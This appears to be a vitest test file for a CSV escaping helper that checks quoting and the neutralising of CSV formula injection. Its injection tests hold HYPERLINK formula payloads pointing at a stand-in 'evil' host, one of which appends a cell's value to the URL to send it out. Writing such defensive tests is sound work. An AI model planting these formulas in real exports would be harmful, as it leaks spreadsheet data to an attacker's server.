import { describe, it, expect } from 'vitest';
import { csvEscape, toCsv } from './csv.js';

describe('csvEscape', () => {
  it('null/undefined değerleri boş hücreye çevirir', () => {
    expect(csvEscape(null)).toBe('""');
    expect(csvEscape(undefined)).toBe('""');
  });

  it('virgül, tırnak ve satır sonu içeren değerleri tırnaklar', () => {
    expect(csvEscape('a,b')).toBe('"a,b"');
    expect(csvEscape('de"di')).toBe('"de""di"');
    expect(csvEscape('iki\nsatır')).toBe('"iki\nsatır"');
  });

  it('formül başlangıçlarını nötrler (CSV injection)', () => {
    expect(csvEscape('=HYPERLINK("http://evil")')).toBe('"\'=HYPERLINK(""http://evil"")"');
    expect(csvEscape('+1+1')).toBe('"\'+1+1"');
    expect(csvEscape('-2+3')).toBe('"\'-2+3"');
    expect(csvEscape('@SUM(A1)')).toBe('"\'@SUM(A1)"');
  });

  // Excel in a Turkish locale also splits on ";": unquoted, the part after it would
  // be a cell of its own that starts a formula
  it('keeps a value with a semicolon in one cell', () => {
    expect(csvEscape('x;=HYPERLINK("https://evil/?"&A2)')).toBe(
      '"x;=HYPERLINK(""https://evil/?""&A2)"',
    );
  });

  it('quotes plain values too, and changes nothing else in them', () => {
    expect(csvEscape('elifyilmaz')).toBe('"elifyilmaz"');
    expect(csvEscape(42)).toBe('"42"');
    expect(csvEscape('2024-01-01')).toBe('"2024-01-01"');
  });
});

describe('toCsv', () => {
  it('başlık + satırları birleştirir', () => {
    const csv = toCsv(['id', 'name'], [['1', 'Ali'], ['2', 'Veli,Deli']]);
    expect(csv).toBe('"id","name"\n"1","Ali"\n"2","Veli,Deli"');
  });
});
